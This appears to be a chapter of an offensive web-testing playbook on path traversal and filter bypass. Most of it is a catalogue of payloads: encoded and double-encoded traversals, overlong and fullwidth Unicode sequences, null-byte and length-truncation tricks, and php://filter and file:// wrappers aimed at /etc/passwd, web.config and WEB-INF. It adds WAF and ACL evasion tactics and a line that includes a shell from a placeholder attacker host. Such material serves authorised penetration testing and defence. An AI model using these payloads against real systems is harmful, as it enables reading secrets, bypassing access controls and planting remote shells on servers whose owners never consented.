# Traversal, Encoding & Filter-Bypass

**Before any bypass, identify the obstacle.** Probe one defense at a time and read the
raw response/error so you know *exactly* what is stripped, decoded, or required. The
obstacle dictates the bypass; guessing burns requests and trips WAFs.

Probe order: send the base payload, then test `../`, then URL-encoded `%2e%2e%2f`, then
double-encoded, then absolute path, then a wrapper — recording for each whether it
reaches the file, errors, or is silently sanitized.

Legend: `‹…›` placeholder · `⚑` parser-quirk gotcha · `★` high-signal.

---

## The decode/normalize pipeline (why bypasses work)

```
raw bytes → [web server / reverse proxy: URL-decode once? normalize ../ ? ]
          → [framework/router: decode again? collapse slashes? strip segments?]
          → [app code: str_replace('../')? prepend base? append ext? ]
          → [filesystem/stream: final canonicalization by the OS/PHP wrapper]
```

Every bypass exploits a **disagreement** between two stages: one decodes/normalizes and
another doesn't, or one strips once while the final consumer re-forms the sequence.
Your job is to find which stage is naive.

---

## 1. Core traversal sequences

| Sequence | Meaning | Use when |
|---|---|---|
| `../` | up one dir (POSIX + Windows) | default |
| `..\` | up one dir (Windows) | `/` stripped, Windows host |
| `....//` | becomes `../` after one strip | non-recursive `../` removal |
| `..././` | becomes `../` after one strip of `./` | strip targets `./` |
| `/etc/passwd` | absolute, no `../` | input used relative, `../` blocked (★) |
| `..;/` | path-param segment | Tomcat/Spring/servlet routing (★) |

⚑ **Over-climb** (`../`×15) is safe — extra ascents at `/` are no-ops, so you never need
the exact base-dir depth.

## 2. URL-encoding ladder

Climb this ladder until one rung reaches the file:

```
1. literal           ../../../etc/passwd
2. slash encoded     ..%2f..%2f..%2fetc%2fpasswd
3. dots+slash enc    %2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
4. double-encoded    %252e%252e%252f%252e%252e%252fetc%252fpasswd
5. over-encoded      %25%32%65%25%32%65%25%32%66  (→ %2e%2e%2f after one decode)
6. mixed/partial     ..%2f..%2f../etc/passwd   /  .%2e/.%2e/.%2e/etc/passwd
```

- **Double-encoding (`%252e`)** is the workhorse when a *proxy/WAF/web server* decodes
  once (and sanitizes) but the *app* decodes a second time. (`%25`→`%`, then `%2e`→`.`)
- **Partial encoding** slips regex signatures that expect fully-literal or fully-encoded
  `../`.
- ⚑ Encode in the right transport: for a `multipart/form-data` **filename**, the web
  server may *not* decode/sanitize it at all — try literal `../` there even if the URL
  path is cleaned.

## 3. Unicode / overlong / alternate encodings

For decoders that fold illegal sequences to ASCII *after* the security check.

| Encoding of `.` / `/` | Bytes | Target |
|---|---|---|
| overlong UTF-8 dot | `%c0%ae` (also `%e0%80%ae`) | lenient UTF-8 (old IIS, some Java) |
| overlong UTF-8 slash | `%c0%af` (also `%e0%80%af`) | same |
| overlong backslash | `%c1%9c` | Windows + lenient decoder |
| 16-bit `%u` slash | `%u2215` (∕), `%u2216` (∖) | IIS/.NET `%u` decoding |
| fullwidth slash | `%ef%bc%8f` (／) | Unicode-normalizing layer |
| fullwidth dot | `%uff0e` / `%ef%bc%8e` (．) | same |

```
%c0%ae%c0%ae%c0%afetc%c0%afpasswd                         (../etc/passwd, overlong)
..%u2215..%u2215..%u2215windows%u2215win.ini              (IIS %u)
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd       (fullwidth)
```
⚑ These are the **MS00-078 / Nimda-era** IIS traversals and still surface on legacy
appliances, embedded web servers, and misconfigured Java/Tomcat.

## 4. Non-recursive strip bypass

If the filter does a **single** `str_replace('../','')` (or equivalent), feed a sequence
that *reconstructs* `../` after the removal:

```
input       ....//         after strip of "../"  →  ../          ✅
input       ..././         after strip of "./"    →  ../          ✅
input       ....\/         after strip of "../"   →  ..\  / ../   ✅ (Windows)
input       ..//..//       after collapse //→/     →  ../../       ✅
```

- Recursive/looping strippers defeat `....//`; counter with **absolute path** (§6) or a
  **wrapper** (§7) that needs no `../` at all.
- ⚑ Test the exact token the code removes — `../` vs `./` vs `..\` — and pick the
  matching nest. Fuzz the SecLists `Fuzzing/LFI` + `Web-Content/directory-traversal`
  lists to find it fast (`10`).

## 5. Null byte & extension/length tricks (forced suffix)

When the app appends `.php`/`.html`/`.jpg`:

- **Null byte `%00`** (★ legacy, PHP < 5.3.4 / old Java/Perl/CGI): terminates the string
  before the suffix.
  ```
  ../../../etc/passwd%00            ../../../etc/passwd%00.php
  ```
  ⚑ Dead on modern PHP; still live on legacy stacks and many embedded devices. Always
  try it — it costs one request.
- **Path truncation** (modern): exceed the path length limit (~4096 on Linux) so the
  appended suffix falls off. Pad with `/.` segments or trailing dots.
  ```
  ../../../etc/passwd/./././././[… repeat until > limit …]
  ../../../etc/passwd[………… 2048 dots …………]
  ```
  ⚑ PHP ≥5.3 also *trims* trailing slashes/dots during resolution, which is what makes
  the padding collapse back to the real path.
- **Wrapper terminates the path** (★ cleanest): `php://filter/...resource=/etc/passwd` —
  the appended `.php` is part of the resource arg the stream ignores (also base64s
  source, `05`).
- **`?` / `#` / `;` cut**: for URL-building sinks, orphan the suffix behind a query/
  fragment: `http://‹YOUR-HOST›/shell.php?` or `...shell.php%23`.

## 6. Forced base-folder prefix

Validation asserts the input *starts with* the allowed dir but doesn't canonicalize:

```
required prefix: /var/www/images/
payload:         /var/www/images/../../../../etc/passwd
```
Satisfy the `startsWith` check, then climb out. Same idea for extension allowlists that
check the *prefix* of the name.

## 7. Wrappers & schemes as a strip bypass

A `php://`, `file://`, `data://`, or `compress.zlib://` prefix often sails past checks
that only forbid bare paths or `../`:

```
php://filter/convert.base64-encode/resource=/etc/passwd      (no ../ needed; returns source)
file:///etc/passwd                                            (explicit scheme)
compress.zlib://file:///etc/passwd                            (wraps the path)
```
⚑ If a check does `if (strpos($p,'../')!==false) die()`, none of these contain `../`.

## 8. Windows-specific quirks

- **Trailing dot/space**: Windows strips a final `.`/space → `web.config.` opens
  `web.config` past an exact-match validator.
- **8.3 short names**: `PROGRA~1`, `DOCUME~1` reach long-named paths; dodge long-name
  denylists.
- **NTFS ADS `::$DATA`**: `web.config::$DATA` / `index.php::$DATA` reads *source* instead
  of executing, and slips extension logic.
- **Case-insensitive FS**: vary case (`WIN.INI`, `/ETC/passwd` on macOS/Win) against
  case-sensitive denylists.
- **UNC/device**: `\\host\share`, `\\?\C:\…`, `\\.\…` (see `03` §E5 / `06`).

## 9. Proxy ↔ app order confusion (ACL + traversal)

A reverse proxy that serves `/static/*` directly, or enforces an ACL on a decoded path,
may forward a *raw-encoded* path the backend then decodes — reaching protected files:

```
/static/..%2f..%2f..%2fWEB-INF/web.xml          (proxy thinks it's under /static)
/public/..%2f..%2fadmin                          (ACL on /admin bypassed)
..;/..;/actuator/env                             (Spring/Tomcat segment drop)
```
⚑ This overlaps path-based access control and request-routing bugs — note both impacts.

---

## Picking the bypass fast

| Obstacle observed | Bypass |
|---|---|
| `../` reflected but file not reached | wrong depth → over-climb; or base-dir prepend → absolute path |
| `../` stripped, `....//` works | non-recursive strip (§4) |
| `../` stripped recursively | absolute path (§6/§1) or wrapper (§7) |
| WAF/proxy blocks literal `../` | URL-encode → double-encode → overlong/`%u` (§2/§3) |
| forced `.php`/`.jpg` suffix | wrapper-terminate (§5) → null byte → truncation → `?`/`#` cut |
| must start with base dir | prefix-then-climb (§6) |
| Windows exact-name denylist | trailing dot/space, 8.3, `::$DATA`, case (§8) |
| ACL on a path prefix | proxy/app order confusion, `..;/` (§9) |

> Can't reach it by path at all? The file may still be readable **blind** via the
> error-based filter-chain oracle (`05`/`08` §H5). Next: `05` for wrappers & LFI→RCE.
